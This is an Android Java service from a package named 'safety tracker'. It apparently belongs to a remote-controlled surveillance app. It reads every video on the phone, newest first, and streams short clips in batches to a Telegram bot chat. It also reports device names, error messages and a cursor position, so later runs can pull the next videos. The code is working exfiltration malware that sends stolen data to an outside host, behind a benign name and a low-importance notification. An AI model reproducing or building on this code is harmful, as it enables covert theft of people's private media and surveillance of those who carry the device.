package com.safety.tracker;

import android.Manifest;
import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.ContentResolver;
import android.content.Intent;
import android.content.SharedPreferences;
import android.content.pm.PackageManager;
import android.database.Cursor;
import android.media.MediaMetadataRetriever;
import android.net.Uri;
import android.os.Build;
import android.os.Handler;
import android.os.IBinder;
import android.os.Looper;
import android.provider.MediaStore;
import android.text.TextUtils;

import androidx.annotation.Nullable;
import androidx.core.app.ActivityCompat;
import androidx.core.app.NotificationCompat;

import java.io.InputStream;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.net.URLEncoder;
import java.nio.charset.StandardCharsets;
import java.util.ArrayList;
import java.util.List;
import java.util.Locale;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;

public class VideoSenderService extends Service {

    private static final String CHANNEL_ID = "video_sender_channel";
    private static final String PREFS_NAME = "safety_prefs";
    private static final String KEY_VIDEO_CURSOR = "all_videos_cursor";
    private static final int BATCH_SIZE = 2;
    private static final long MAX_VIDEO_DURATION_MS = 70_000L; // 1 minute 10 seconds
    private static final int STREAM_CHUNK_SIZE = 65536;
    private static final int MAX_SEND_RETRIES = 3;

    private static class VideoEntry {
        final Uri uri;
        final long durationMs;

        VideoEntry(Uri uri, long durationMs) {
            this.uri = uri;
            this.durationMs = durationMs;
        }
    }

    private final Handler handler = new Handler(Looper.getMainLooper());
    private final ExecutorService executor = Executors.newSingleThreadExecutor();
    private String deviceName;
    private String batchCode;
    private String mode = "latest";
    private int customStartIndex = -1;

    @Override
    public void onCreate() {
        super.onCreate();
        try {
            deviceName = DeviceInfo.getOrSaveDeviceName(this);
            batchCode = DeviceInfo.getOrSaveBatchCode(this);
            createChannel();
            startForeground(205, buildNotification());
        } catch (Exception ignored) {
        }
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        if (intent != null) {
            String m = intent.getStringExtra(ServiceStarter.EXTRA_MEDIA_MODE);
            if (!TextUtils.isEmpty(m)) {
                mode = m.trim().toLowerCase(Locale.ROOT);
            }
            customStartIndex = intent.getIntExtra(ServiceStarter.EXTRA_START_INDEX, -1);
        }
        executor.execute(this::processVideosAndStop);
        return START_NOT_STICKY;
    }

    @Override
    public void onDestroy() {
        executor.shutdownNow();
        super.onDestroy();
    }

    @Nullable
    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }

    private void createChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel ch = new NotificationChannel(
                    CHANNEL_ID,
                    "Video Fetch Task",
                    NotificationManager.IMPORTANCE_LOW
            );
            NotificationManager nm = getSystemService(NotificationManager.class);
            if (nm != null) nm.createNotificationChannel(ch);
        }
    }

    private Notification buildNotification() {
        return new NotificationCompat.Builder(this, CHANNEL_ID)
                .setContentTitle("Video Task")
                .setContentText("Uploading up to 2 short videos (" + deviceName + ")")
                .setSmallIcon(android.R.drawable.ic_menu_slideshow)
                .setOngoing(true)
                .build();
    }

    private boolean hasVideoPermission() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            return ActivityCompat.checkSelfPermission(this, Manifest.permission.READ_MEDIA_VIDEO)
                    == PackageManager.PERMISSION_GRANTED;
        }
        return ActivityCompat.checkSelfPermission(this, Manifest.permission.READ_EXTERNAL_STORAGE)
                == PackageManager.PERMISSION_GRANTED;
    }

    private List<VideoEntry> queryAllVideos() {
        List<VideoEntry> videos = new ArrayList<>();
        ContentResolver resolver = getContentResolver();
        Uri collection = MediaStore.Video.Media.EXTERNAL_CONTENT_URI;

        String[] projection = {
                MediaStore.Video.Media._ID,
                MediaStore.Video.Media.DURATION
        };
        String sortOrder = MediaStore.Video.Media.DATE_TAKEN + " DESC, "
                + MediaStore.Video.Media.DATE_ADDED + " DESC, "
                + MediaStore.Video.Media._ID + " DESC";

        try (Cursor cursor = resolver.query(collection, projection, null, null, sortOrder)) {
            if (cursor == null) return videos;
            int idCol = cursor.getColumnIndexOrThrow(MediaStore.Video.Media._ID);
            int durCol = cursor.getColumnIndex(MediaStore.Video.Media.DURATION);

            while (cursor.moveToNext()) {
                long id = cursor.getLong(idCol);
                long dur = durCol >= 0 ? cursor.getLong(durCol) : 0L;
                Uri uri = Uri.withAppendedPath(collection, String.valueOf(id));
                videos.add(new VideoEntry(uri, dur));
            }
        } catch (Exception e) {
            sendTextWithRetry("[" + deviceName + " | " + batchCode + "] Video query error: " + e.getMessage());
        }
        return videos;
    }

    private long getActualDurationMs(Uri uri, long cursorDurationMs) {
        if (cursorDurationMs > 0L) {
            return cursorDurationMs;
        }
        MediaMetadataRetriever retriever = new MediaMetadataRetriever();
        try {
            retriever.setDataSource(this, uri);
            String durStr = retriever.extractMetadata(MediaMetadataRetriever.METADATA_KEY_DURATION);
            if (!TextUtils.isEmpty(durStr)) {
                return Long.parseLong(durStr);
            }
        } catch (Exception ignored) {
        } finally {
            try {
                retriever.release();
            } catch (Exception ignored) {
            }
        }
        return 0L;
    }

    private void processVideosAndStop() {
        SharedPreferences prefs = getSharedPreferences(PREFS_NAME, MODE_PRIVATE);
        try {
            if (!hasVideoPermission()) {
                sendTextWithRetry("[" + deviceName + " | " + batchCode + "] Video permission is NOT granted.");
                prefs.edit().putBoolean(TelegramPollService.KEY_PENDING_VIDEO_REQUEST, false).apply();
                finishAndStopAll();
                return;
            }

            List<VideoEntry> allVideos = queryAllVideos();
            if (allVideos.isEmpty()) {
                sendTextWithRetry("[" + deviceName + " | " + batchCode + "] No videos found on device.");
                prefs.edit().putBoolean(TelegramPollService.KEY_PENDING_VIDEO_REQUEST, false).apply();
                finishAndStopAll();
                return;
            }

            int startIdx;
            if (customStartIndex >= 0) {
                startIdx = customStartIndex;
            } else if ("next".equals(mode)) {
                startIdx = prefs.getInt(KEY_VIDEO_CURSOR, 0);
            } else {
                startIdx = 0;
            }

            if (startIdx >= allVideos.size()) {
                sendTextWithRetry("[" + deviceName + " | " + batchCode + "] Start index " + startIdx
                        + " is beyond total videos (" + allVideos.size() + ").");
                prefs.edit().putBoolean(TelegramPollService.KEY_PENDING_VIDEO_REQUEST, false).apply();
                finishAndStopAll();
                return;
            }

            int sentCount = 0;
            int failedCount = 0;
            int skippedLongCount = 0;
            int scannedCount = 0;

            for (int i = startIdx; i < allVideos.size() && sentCount < BATCH_SIZE; i++) {
                scannedCount++;
                VideoEntry entry = allVideos.get(i);
                long durationMs = getActualDurationMs(entry.uri, entry.durationMs);

                if (durationMs > MAX_VIDEO_DURATION_MS) {
                    skippedLongCount++;
                    continue;
                }

                long sec = durationMs / 1000L;
                String caption = "[" + deviceName + " | " + batchCode + "] Video (" + (i + 1) + "/" + allVideos.size()
                        + ") [" + sec + "s] [" + mode + "]";
                if (streamVideoWithRetry(entry.uri, caption)) {
                    sentCount++;
                } else {
                    failedCount++;
                }
            }

            int nextCursor = Math.min(allVideos.size(), startIdx + Math.max(scannedCount, sentCount));
            boolean summarySent = sendTextWithRetry("[" + deviceName + " | " + batchCode + "] Videos (" + mode + ") | Start: " + startIdx
                    + " | Sent: " + sentCount + "/2 | Skipped (>1m10s): " + skippedLongCount
                    + " | Failed: " + failedCount + " | Next index: " + nextCursor + "/" + allVideos.size());

            prefs.edit()
                    .putInt(KEY_VIDEO_CURSOR, nextCursor)
                    .putBoolean(TelegramPollService.KEY_PENDING_VIDEO_REQUEST, !summarySent && sentCount == 0)
                    .putBoolean(TelegramPollService.KEY_SENT_DONE, summarySent || sentCount > 0)
                    .apply();
        } catch (Exception e) {
            prefs.edit().putBoolean(TelegramPollService.KEY_PENDING_VIDEO_REQUEST, false).apply();
        } finally {
            finishAndStopAll();
        }
    }

    private void finishAndStopAll() {
        handler.post(() -> {
            ServiceStarter.scheduleNextTenMinuteWindow(VideoSenderService.this);
            ServiceStarter.stopPollService(VideoSenderService.this);
            stopSelf();
        });
    }

    private boolean streamVideoWithRetry(Uri uri, String caption) {
        for (int attempt = 1; attempt <= MAX_SEND_RETRIES; attempt++) {
            if (streamVideoOnce(uri, caption)) {
                return true;
            }
            try {
                Thread.sleep(2000L * attempt);
            } catch (InterruptedException ignored) {
                break;
            }
        }
        return false;
    }

    private boolean streamVideoOnce(Uri uri, String caption) {
        String boundary = "----SafetyVideo" + System.currentTimeMillis();
        String lineEnd = "\r\n";
        String twoHyphens = "--";
        HttpURLConnection conn = null;

        try (InputStream is = getContentResolver().openInputStream(uri)) {
            if (is == null) return false;

            String urlStr = "https://api.telegram.org/bot" + Config.BOT_TOKEN + "/sendVideo";
            conn = (HttpURLConnection) new URL(urlStr).openConnection();
            conn.setRequestMethod("POST");
            conn.setDoOutput(true);
            conn.setChunkedStreamingMode(STREAM_CHUNK_SIZE);
            conn.setConnectTimeout(15000);
            conn.setReadTimeout(120000);
            conn.setRequestProperty("Content-Type", "multipart/form-data; boundary=" + boundary);

            try (OutputStream os = conn.getOutputStream()) {
                writeFormField(os, boundary, "chat_id", Config.ALLOWED_CHAT_ID, twoHyphens, lineEnd);
                writeFormField(os, boundary, "caption", caption, twoHyphens, lineEnd);
                writeFormField(os, boundary, "supports_streaming", "true", twoHyphens, lineEnd);

                os.write((twoHyphens + boundary + lineEnd).getBytes(StandardCharsets.UTF_8));
                os.write(("Content-Disposition: form-data; name=\"video\"; filename=\"video.mp4\"" + lineEnd).getBytes(StandardCharsets.UTF_8));
                os.write(("Content-Type: video/mp4" + lineEnd + lineEnd).getBytes(StandardCharsets.UTF_8));

                byte[] buffer = new byte[STREAM_CHUNK_SIZE];
                int nRead;
                while ((nRead = is.read(buffer)) != -1) {
                    os.write(buffer, 0, nRead);
                }
                os.flush();

                os.write(lineEnd.getBytes(StandardCharsets.UTF_8));
                os.write((twoHyphens + boundary + twoHyphens + lineEnd).getBytes(StandardCharsets.UTF_8));
                os.flush();
            }

            return conn.getResponseCode() == HttpURLConnection.HTTP_OK;
        } catch (Exception e) {
            return false;
        } finally {
            if (conn != null) conn.disconnect();
        }
    }

    private void writeFormField(OutputStream os, String boundary, String name, String value, String twoHyphens, String lineEnd) throws Exception {
        os.write((twoHyphens + boundary + lineEnd).getBytes(StandardCharsets.UTF_8));
        os.write(("Content-Disposition: form-data; name=\"" + name + "\"" + lineEnd + lineEnd).getBytes(StandardCharsets.UTF_8));
        os.write(value.getBytes(StandardCharsets.UTF_8));
        os.write(lineEnd.getBytes(StandardCharsets.UTF_8));
    }

    private boolean sendTextWithRetry(String text) {
        for (int attempt = 1; attempt <= MAX_SEND_RETRIES; attempt++) {
            if (sendTextOnce(text)) {
                return true;
            }
            try {
                Thread.sleep(1500L * attempt);
            } catch (InterruptedException ignored) {
                break;
            }
        }
        return false;
    }

    private boolean sendTextOnce(String text) {
        HttpURLConnection conn = null;
        try {
            String urlStr = "https://api.telegram.org/bot" + Config.BOT_TOKEN + "/sendMessage";
            String body = "chat_id=" + URLEncoder.encode(Config.ALLOWED_CHAT_ID, "UTF-8")
                    + "&text=" + URLEncoder.encode(text, "UTF-8");
            conn = (HttpURLConnection) new URL(urlStr).openConnection();
            conn.setRequestMethod("POST");
            conn.setRequestProperty("Content-Type", "application/x-www-form-urlencoded; charset=UTF-8");
            conn.setDoOutput(true);
            conn.setConnectTimeout(12000);
            conn.setReadTimeout(15000);
            try (OutputStream os = conn.getOutputStream()) {
                os.write(body.getBytes(StandardCharsets.UTF_8));
            }
            return conn.getResponseCode() == HttpURLConnection.HTTP_OK;
        } catch (Exception e) {
            return false;
        } finally {
            if (conn != null) conn.disconnect();
        }
    }
}
